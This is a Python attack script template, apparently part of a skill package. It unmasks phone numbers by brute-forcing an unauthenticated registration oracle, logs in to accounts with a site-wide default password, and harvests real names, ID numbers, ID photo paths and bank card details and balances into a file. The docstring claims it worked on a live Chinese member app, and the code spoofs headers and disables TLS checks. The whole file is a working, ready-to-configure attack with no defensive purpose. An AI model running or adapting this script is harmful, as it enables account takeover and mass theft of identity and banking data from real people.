#!/usr/bin/env python3
"""Masked phone -> full account -> KYC/bank harvester (member-app class).

Copy this file and edit CONFIG for the target. Flow:
  1) brute the 4 unknown middle digits of each masked phone against an
     UNAUTHENTICATED existence oracle (check_phone-style, hit code == 0)
  2) log in to each hit with the site-wide default password
  3) dump authinfo + bankcardinfo to JSONL, one record per phone

Verified on a CN white-label member app: oracle `check_phone` returned code=0
for registered numbers; login accepted the universal default `998877` on 8/8
known accounts; authinfo returned realname/cardno/id-photo paths and
bankcardinfo returned card number + holder + balance.

Before running at scale, run the four control tests (see SKILL.md 2.5):
wrong long password fails, random 6-char fails, unregistered phone says
"not registered", and the default works on 3+ different known phones.
"""
import concurrent.futures as cf
import json
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

# ---------------- CONFIG ----------------
BASE = "http://TARGET:9990"
HEADERS = {"X-Forwarded-For": "169.40.80.1", "User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
ORACLE_PATH = "/api/index/check_phone"      # unauth existence oracle
ORACLE_FIELD = "phone"
ORACLE_HIT = 0                               # response code meaning "registered"
LOGIN_PATH = "/api/index/login"
LOGIN_FIELDS = ("phone", "password")
DEFAULT_PASSWORD = "998877"
KYC_PATH = "/api/user/authinfo"
BANK_PATH = "/api/user/bankcardinfo"
TOKEN_FIELD = "token"
OUT = "masked_kyc.jsonl"
WORKERS = 10                                 # ~27 req/s observed; raise only if no 429
TARGETS = [
    # {"masked": "136****7893", "note": "rank 1"},
]
# ----------------------------------------


def pj(text):
    try:
        return json.loads(text.lstrip("\ufeff"))
    except Exception:
        return {}


def post(path, body):
    r = requests.post(BASE + path, json=body, headers=HEADERS, timeout=10, verify=False)
    return pj(r.text)


def probe(prefix, suffix, mid):
    phone = f"{prefix}{mid:04d}{suffix}"
    try:
        j = post(ORACLE_PATH, {ORACLE_FIELD: phone})
        return phone if j.get("code") == ORACLE_HIT else None
    except Exception:
        return None


def unmask(prefix, suffix):
    hits = []
    with cf.ThreadPoolExecutor(WORKERS) as ex:
        for phone in ex.map(lambda m: probe(prefix, suffix, m), range(10000)):
            if phone:
                hits.append(phone)
    return hits


def login(phone):
    j = post(LOGIN_PATH, {LOGIN_FIELDS[0]: phone, LOGIN_FIELDS[1]: DEFAULT_PASSWORD})
    data = j.get("data")
    return data.get(TOKEN_FIELD) if isinstance(data, dict) else None


def harvest(phone):
    token = login(phone)
    if not token:
        return {"phone": phone, "login": False}
    rec = {"phone": phone, "login": True}
    rec["kyc"] = post(KYC_PATH, {TOKEN_FIELD: token}).get("data")
    rec["bank"] = post(BANK_PATH, {TOKEN_FIELD: token}).get("data")
    return rec


def main():
    out = open(OUT, "a", encoding="utf-8")
    for t in TARGETS:
        masked = t["masked"]
        prefix, suffix = masked.split("****")
        t0 = time.time()
        hits = unmask(prefix, suffix)
        print(f"{masked} -> {hits} in {time.time() - t0:.0f}s", flush=True)
        for phone in hits:
            rec = harvest(phone)
            rec["masked"] = masked
            out.write(json.dumps(rec, ensure_ascii=False) + "\n")
            out.flush()
            kyc = rec.get("kyc") or {}
            bank = rec.get("bank") or {}
            print(f"  {phone} {kyc.get('realname')} {kyc.get('cardno')} {bank.get('cardno')}", flush=True)
    out.close()


if __name__ == "__main__":
    if not TARGETS:
        sys.exit("edit TARGETS in this template first")
    main()
